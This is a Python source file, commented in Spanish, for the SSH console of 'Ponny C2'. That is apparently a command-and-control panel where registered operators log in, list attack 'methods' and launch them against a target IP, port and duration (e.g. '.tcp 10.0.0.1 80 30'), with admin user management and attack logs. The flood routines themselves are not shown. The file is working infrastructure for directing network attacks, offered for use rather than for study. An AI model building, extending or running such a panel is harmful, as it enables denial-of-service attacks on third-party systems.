"""
server/cnc_ssh_server.py
Servidor SSH propio de Ponny C2 basado en Paramiko ServerInterface.

Autenticación: valida username/password directamente contra SQLite.
El usuario NO necesita existir en el sistema operativo.
No entrega shell del SO. Solo abre la consola interna del CNC.

Uso:
    python main.py --ssh-server
    python main.py --ssh-server --host 0.0.0.0 --port 2222

Conexión:
    ssh admin@127.0.0.1 -p 2222
"""

import os
import socket
import threading

import paramiko

from services.user_service import UserService
from services.method_service import MethodService
from services.attack_service import AttackService
from services.log_service import LogService
from repositories.ongoing_repository import OngoingRepository
from views.console_view import PONNY_BANNER, SEPARATOR

_BASE_DIR     = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
HOST_KEY_PATH = os.path.join(_BASE_DIR, "data", "cnc_host_key")

SEP      = "═" * 55
SEP_THIN = "─" * 55

# ANSI escape sequences
_ANSI_CLEAR       = "\033[2J\033[H"   # Limpiar pantalla + cursor al inicio
_ANSI_ALT_ENTER   = "\033[?1049h"     # Entrar al alternate screen buffer
_ANSI_ALT_EXIT    = "\033[?1049l"     # Salir del alternate screen buffer

HELP_USER = [
    ("methods",                      "Listar métodos disponibles"),
    ("ongoing",                      "Ver acciones en curso propias"),
    ("logs",                         "Ver historial de logs propios"),
    (".método target [port] [time]", "Ejecutar método  ej: .tcp 10.0.0.1 80 30"),
    ("clear / cls",                  "Limpiar pantalla"),
    ("logout / exit",                "Cerrar sesión"),
    ("help",                         "Mostrar ayuda"),
]
HELP_ADMIN = [
    ("register",                     "Registrar nuevo usuario"),
    ("users",                        "Listar usuarios registrados"),
    ("methods",                      "Listar métodos disponibles"),
    ("ongoing",                      "Ver todas las acciones en curso"),
    ("logs",                         "Ver todos los logs"),
    (".método target [port] [time]", "Ejecutar método  ej: .tcp 10.0.0.1 80 30"),
    ("clear / cls",                  "Limpiar pantalla"),
    ("logout / exit",                "Cerrar sesión"),
    ("help",                         "Mostrar ayuda"),
]


# ──────────────────────────────────────────────────────────────────────────────
#  ServerInterface — autenticación y eventos de canal
# ──────────────────────────────────────────────────────────────────────────────

class _CNCServerInterface(paramiko.ServerInterface):

    def __init__(self):
        self._user_service      = UserService()
        self.authenticated_user = None
        self.shell_event        = threading.Event()

    def check_channel_request(self, kind, chanid):
        if kind == "session":
            return paramiko.OPEN_SUCCEEDED
        return paramiko.OPEN_FAILED_ADMINISTRATIVELY_PROHIBITED

    def get_allowed_auths(self, username):
        return "password"

    def check_auth_password(self, username, password):
        user = self._user_service.login(username, password)
        if user:
            self.authenticated_user = user
            return paramiko.AUTH_SUCCESSFUL
        return paramiko.AUTH_FAILED

    def check_channel_shell_request(self, channel):
        self.shell_event.set()
        return True

    def check_channel_pty_request(self, channel, term, width, height,
                                   pixelwidth, pixelheight, modes):
        return True

    def check_channel_exec_request(self, channel, command):
        return False  # Solo shell interactivo


# ──────────────────────────────────────────────────────────────────────────────
#  CNCSSHConsole — consola interactiva sobre el canal SSH
# ──────────────────────────────────────────────────────────────────────────────

class _CNCSSHConsole:

    def __init__(self, channel, current_user):
        self._channel      = channel
        self._current_user = current_user
        self._users        = UserService()
        self._logs         = LogService()
        self._method_svc   = MethodService()
        self._attack_svc   = AttackService(self._method_svc)
        self._ongoing_repo = OngoingRepository()

    # ── I/O sobre el canal ────────────────────────────────────────────────────

    def _send(self, text: str):
        if not text:
            return
        try:
            text = text.replace("\r\n", "\n").replace("\n", "\r\n")
            self._channel.sendall(text.encode("utf-8", errors="replace"))
        except Exception:
            pass

    def _writeln(self, text: str = ""):
        self._send(text + "\r\n")

    def _write(self, text: str):
        self._send(text)

    def _ok(self,   msg): self._writeln(f"  [OK]    {msg}")
    def _err(self,  msg): self._writeln(f"  [ERROR] {msg}")
    def _info(self, msg): self._writeln(f"  [INFO]  {msg}")
    def _sep(self):       self._writeln(SEP)
    def _thin(self):      self._writeln(SEP_THIN)

    def _clear_screen(self):
        """Limpia pantalla via ANSI — funciona en cualquier cliente SSH con soporte ANSI."""
        self._send(_ANSI_CLEAR)

    def _readline(self, echo: bool = True) -> str | None:
        """Lee una línea del canal caracter a caracter (soporta backspace y Ctrl+C)."""
        line = ""
        while True:
            try:
                data = self._channel.recv(1)
            except Exception:
                return None
            if not data:
                return None
            char = data.decode("utf-8", errors="replace")
            if char in ("\r", "\n"):
                self._send("\r\n")
                return line
            elif char in ("\x7f", "\x08"):      # backspace / DEL
                if line:
                    line = line[:-1]
                    if echo:
                        self._send("\x08 \x08")
            elif char in ("\x03", "\x04"):      # Ctrl+C / Ctrl+D
                self._send("\r\n")
                return None
            else:
                line += char
                if echo:
                    self._send(char)

    def _ask(self, prompt: str) -> str:
        self._write(f"  >> {prompt}: ")
        return (self._readline(echo=True) or "").strip()

    def _ask_password(self, prompt: str = "Contraseña") -> str:
        self._write(f"  >> {prompt}: ")
        return (self._readline(echo=False) or "").strip()

    # ── Pantallas ─────────────────────────────────────────────────────────────

    def _banner(self):
        self._writeln(SEPARATOR)
        self._send(PONNY_BANNER)
        self._writeln("                    P O N N Y   C 2")
        self._writeln("         Creado por M A C H I N E - G U N - S A D O M Y")
        self._writeln(SEPARATOR)

    def _show_help(self):
        entries = HELP_ADMIN if self._current_user.is_admin() else HELP_USER
        self._sep()
        self._writeln("  AYUDA — Ponny C2")
        self._thin()
        self._writeln(f"  {'COMANDO':<35} DESCRIPCIÓN")
        self._thin()
        for name, desc in entries:
            self._writeln(f"  {name:<35} {desc}")
        self._sep()

    def _list_methods(self):
        methods = self._method_svc.list_methods()
        self._sep()
        self._writeln("  MÉTODOS DISPONIBLES")
        self._thin()
        if not methods:
            self._info("No hay métodos en methods.json.")
            self._sep()
            return
        self._writeln(
            f"  {'MÉTODO':<8} {'LAYER':<6} {'TIPO':<12} {'PUERTO':<8} {'ESTADO':<14} DESCRIPCIÓN"
        )
        self._thin()
        for m in methods:
            estado = "ACTIVO" if m.enabled else "DESHABILITADO"
            self._writeln(
                f"  {m.name_method:<8} {m.layer:<6} {m.type:<12} "
                f"{m.default_port:<8} {estado:<14} {m.description}"
            )
        self._sep()

    def _show_ongoing(self):
        ongs = self._ongoing_repo.find_visible_for_user(self._current_user)
        self._sep()
        self._writeln("  ACCIONES EN CURSO")
        self._thin()
        if not ongs:
            self._info("Sin acciones en curso registradas.")
            self._sep()
            return
        self._writeln(
            f"  {'ID':<5} {'MÉTODO':<8} {'TARGET':<22} {'PORT':<6} {'TIME':<6} {'LAYER':<6} STATUS"
        )
        self._thin()
        for o in ongs:
            self._writeln(
                f"  {o.id:<5} {o.name_method:<8} {o.target:<22} "
                f"{o.port:<6} {o.time:<6} {o.layer:<6} {o.status}"
            )
        self._sep()

    def _show_logs(self):
        logs = self._logs.get_logs(self._current_user)
        self._sep()
        self._writeln("  HISTORIAL DE LOGS")
        self._thin()
        if not logs:
            self._info("Sin registros.")
            self._sep()
            return
        self._writeln(f"  {'STATUS':<12} {'ACCIÓN':<18} {'TARGET':<20} MENSAJE")
        self._thin()
        for log in logs:
            self._writeln(
                f"  [{log.status.upper():<10}] {log.action:<18} "
                f"{log.target:<20} {log.message[:38]}"
            )
        self._sep()

    def _users_list(self):
        users = self._users.list_users()
        self._sep()
        self._writeln("  USUARIOS REGISTRADOS")
        self._thin()
        if not users:
            self._info("Sin usuarios registrados.")
            self._sep()
            return
        self._writeln(f"  {'ID':<5} {'USERNAME':<20} {'ROL':<10} CREADO")
        self._thin()
        for u in users:
            self._writeln(f"  {u.id:<5} {u.username:<20} {u.role:<10} {u.created_at or ''}")
        self._sep()

    def _register(self):
        self._sep()
        self._writeln("  REGISTRAR NUEVO USUARIO")
        self._thin()
        username = self._ask("Username")
        if not username:
            self._err("El username no puede estar vacío.")
            return
        password = self._ask_password("Contraseña")
        if not password:
            self._err("La contraseña no puede estar vacía.")
            return
        try:
            user = self._users.register(username, password)
            self._ok(f"Usuario '{user.username}' creado con rol '{user.role}'.")
        except ValueError as e:
            self._err(str(e))

    def _run_method_command(self, raw: str):
        parts = raw[1:].split()
        if not parts:
            self._err("Sintaxis: .método target [port] [time]")
            return

        name_method = parts[0].lower()
        if len(parts) < 2:
            self._err(f"Falta el target. Ejemplo: .{name_method} 192.168.1.10")
            return

        target   = parts[1]
        port     = int(parts[2]) if len(parts) > 2 and parts[2].isdigit() else None
        time_val = int(parts[3]) if len(parts) > 3 and parts[3].isdigit() else None

        method = self._method_svc.get_method(name_method)
        if not method:
            self._err("El método ingresado no existe.")
            return

        credentials = None
        if method.type == "ssh":
            self._thin()
            self._info("Credenciales del CNC para autorizar el probe SSH:")
            ssh_user = self._ask("Username")
            ssh_pass = self._ask_password("Contraseña")
            authorized = self._users.login(ssh_user, ssh_pass)
            if not authorized:
                self._err("Usuario SSH no autorizado en la DB.")
                return
            credentials = {"username": ssh_user, "password": ssh_pass}

        attack = self._attack_svc.create(
            name_method=name_method,
            target=target,
            port=port,
            time=time_val,
            user_id=self._current_user.id,
            credentials=credentials
        )
        if attack:
            self._sep()
            self._ok("Acción registrada:")
            self._writeln(f"  {attack}")
            self._sep()

    # ── Loop principal ────────────────────────────────────────────────────────

    def run(self):
        # Alternate screen buffer: reduce historial visible con scroll
        self._send(_ANSI_ALT_ENTER)
        self._clear_screen()

        try:
            self._banner()
            self._ok(
                f"Sesión iniciada como '{self._current_user.username}' [{self._current_user.role}]."
            )
            self._info("Escribe 'help' para ver los comandos disponibles.")
            self._writeln()

            while True:
                self._write(f"  [{self._current_user.username}]> ")
                raw = self._readline(echo=True)

                if raw is None:          # Ctrl+C / Ctrl+D / canal cerrado
                    break

                cmd       = raw.strip()
                cmd_lower = cmd.lower()

                if not cmd:
                    continue
                elif cmd_lower in ("exit", "logout"):
                    self._info("Sesión cerrada.")
                    break
                elif cmd_lower in ("clear", "cls"):
                    # Limpiar pantalla via ANSI + re-mostrar banner
                    self._clear_screen()
                    self._banner()
                elif cmd_lower == "help":
                    self._show_help()
                elif cmd_lower == "methods":
                    self._list_methods()
                elif cmd_lower == "ongoing":
                    self._show_ongoing()
                elif cmd_lower == "logs":
                    self._show_logs()
                elif cmd_lower == "users":
                    if not self._current_user.is_admin():
                        self._err("No tienes permisos para usar este comando.")
                    else:
                        self._users_list()
                elif cmd_lower == "register":
                    if not self._current_user.is_admin():
                        self._err("No tienes permisos para usar este comando.")
                    else:
                        self._register()
                elif cmd_lower.startswith("."):
                    self._run_method_command(cmd)
                else:
                    self._err(f"Comando desconocido: '{cmd_lower}'. Escribe 'help'.")

        finally:
            # Restaurar pantalla normal al cerrar sesión
            self._send(_ANSI_ALT_EXIT)


# ──────────────────────────────────────────────────────────────────────────────
#  CNCSSHServer — listener principal
# ──────────────────────────────────────────────────────────────────────────────

class CNCSSHServer:
    """Servidor SSH propio para Ponny C2. No usa OpenSSH ni shell del SO."""

    def __init__(self, host: str = "0.0.0.0", port: int = 2222):
        self._host     = host
        self._port     = port
        self._host_key = self._load_or_generate_host_key()
        self._running  = False
        self._sock     = None

    def _load_or_generate_host_key(self) -> paramiko.RSAKey:
        os.makedirs(os.path.dirname(HOST_KEY_PATH), exist_ok=True)
        if os.path.exists(HOST_KEY_PATH):
            return paramiko.RSAKey.from_private_key_file(HOST_KEY_PATH)
        print("[SSH-SRV] Generando host key RSA 2048 (primera ejecución)...")
        key = paramiko.RSAKey.generate(2048)
        key.write_private_key_file(HOST_KEY_PATH)
        print(f"[SSH-SRV] Host key guardada en {HOST_KEY_PATH}")
        return key

    def start(self):
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((self._host, self._port))
        self._sock.listen(10)
        self._sock.settimeout(1.0)   # Permite revisar self._running cada segundo
        self._running = True

        print(f"[SSH-SRV] Servidor CNC escuchando en {self._host}:{self._port}")
        print(f"[SSH-SRV] Conectar: ssh <usuario>@<IP> -p {self._port}")
        print(f"[SSH-SRV] Ctrl+C para detener.")

        try:
            while self._running:
                try:
                    client, addr = self._sock.accept()
                except socket.timeout:
                    continue   # Revisar self._running y volver a esperar
                print(f"[SSH-SRV] Conexión desde {addr[0]}:{addr[1]}")
                threading.Thread(
                    target=self._handle_client,
                    args=(client, addr),
                    daemon=True
                ).start()
        except KeyboardInterrupt:
            pass   # Capturado limpiamente
        finally:
            self.stop()

    def stop(self):
        self._running = False
        print("\n  [INFO] Deteniendo servidor SSH...")
        if self._sock:
            try:
                self._sock.close()
            except Exception:
                pass
            self._sock = None
        print("  [OK]  Servidor SSH detenido.")

    def _handle_client(self, client_sock, addr):
        transport = paramiko.Transport(client_sock)
        transport.add_server_key(self._host_key)
        server_if = _CNCServerInterface()

        try:
            transport.start_server(server=server_if)
        except paramiko.SSHException as e:
            print(f"[SSH-SRV] Negociación fallida ({addr[0]}): {e}")
            client_sock.close()
            return

        # Esperar canal (hasta 20 s)
        channel = transport.accept(20)
        if channel is None:
            print(f"[SSH-SRV] Sin canal ({addr[0]})")
            transport.close()
            return

        # Esperar shell request (hasta 10 s)
        server_if.shell_event.wait(10)
        if not server_if.shell_event.is_set():
            print(f"[SSH-SRV] Sin shell request ({addr[0]})")
            channel.close()
            transport.close()
            return

        user = server_if.authenticated_user
        if not user:
            channel.close()
            transport.close()
            return

        print(f"[SSH-SRV] Sesión: {user.username} [{user.role}] desde {addr[0]}")
        try:
            _CNCSSHConsole(channel, user).run()
        except Exception as e:
            print(f"[SSH-SRV] Error en sesión ({user.username}): {e}")
        finally:
            channel.close()
            transport.close()
            print(f"[SSH-SRV] Cerrada: {user.username} ({addr[0]})")
